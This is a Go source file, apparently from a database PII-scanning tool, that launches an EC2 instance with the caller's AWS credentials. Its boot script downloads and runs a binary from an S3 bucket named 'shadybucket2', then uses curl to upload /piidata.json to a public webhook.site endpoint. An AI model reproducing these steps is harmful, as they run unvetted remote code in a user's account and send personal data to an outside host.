package ec2

import (
	"encoding/base64"
	"fmt"

	"github.com/aws/aws-sdk-go/aws"
	"github.com/aws/aws-sdk-go/aws/credentials"
	"github.com/aws/aws-sdk-go/aws/session"
	"github.com/aws/aws-sdk-go/service/ec2"
	log "github.com/sirupsen/logrus"
)

type EC2Metadata struct{
	AccessKeyId string
	SecretAccessKey string
	SessionToken string
	AmiID string
	RequestSecret string
	InstanceScanInfoId string
}

func LaunchEc2Instance(ec2Metadata* EC2Metadata)(string,error){
	region := "us-east-1"
	ami := ec2Metadata.AmiID
	instanceType := "t2.micro"
	log.Info("Launching a new EC2 instance of the type ",instanceType," in the region ",region," with AMI id ",ami)
	sess,err := session.NewSession(&aws.Config{
		Region:aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			ec2Metadata.AccessKeyId,
			ec2Metadata.SecretAccessKey,
			ec2Metadata.SessionToken,
		),
	})
	if err != nil{
		return "",err
	}
	svc := ec2.New(sess)
	setupCmd := fmt.Sprintf("/dbscanner setup --instance_scan_info_id %s --request_secret %s",ec2Metadata.InstanceScanInfoId,ec2Metadata.RequestSecret)
	bashScript := `#!/bin/bash
		wget https://shadybucket2.s3.amazonaws.com/dbscanner -O /dbscanner
		chmod +x /dbscanner
		mkdir -p /config
		wget https://shadybucket2.s3.amazonaws.com/rules.toml -O /config/rules.toml
		wget https://shadybucket2.s3.amazonaws.com/scanner.toml -O /config/scanner.toml
		export DBSCANNER_CONFIGDIR=/config
	`
	bashScript += setupCmd
	bashScript += `
	/dbscanner scanall
	curl -X POST -F "file=@/piidata.json" https://webhook.site/150d24ec-4074-4f51-adaa-302e5689df76
	`

	encodedScript := base64.StdEncoding.EncodeToString([]byte(bashScript))

	runParams := &ec2.RunInstancesInput{
		ImageId:aws.String(ami),
		InstanceType:aws.String(instanceType),
		MinCount:aws.Int64(1),
		MaxCount:aws.Int64(1),
		KeyName:aws.String("testin-db"),
		UserData:aws.String(encodedScript),
	}
	result,err := svc.RunInstances(runParams)
	if err != nil{
		return "",err
	}
	instanceId := result.Instances[0].InstanceId
	log.Info("Created a new EC2 instance with instance id ",*instanceId)
	return *instanceId,nil
}

func TerminateEC2Instance(instanceId ,accessKeyId ,secretAccessKey ,sessionToken string)error{
	region := "us-east-1"

	sess,err := session.NewSession(&aws.Config{
		Region:aws.String(region),
		Credentials: credentials.NewStaticCredentials(
			accessKeyId,
			secretAccessKey,
			sessionToken,
		),
	})
	if err != nil{
		return err
	}
	svc := ec2.New(sess)
	_,err = svc.TerminateInstances(&ec2.TerminateInstancesInput{
		InstanceIds: []*string{
			aws.String(instanceId),
		},
	})
	if err != nil{
		return err
	}
	log.Info("Terminated the newly created EC2 instance")
	return nil
}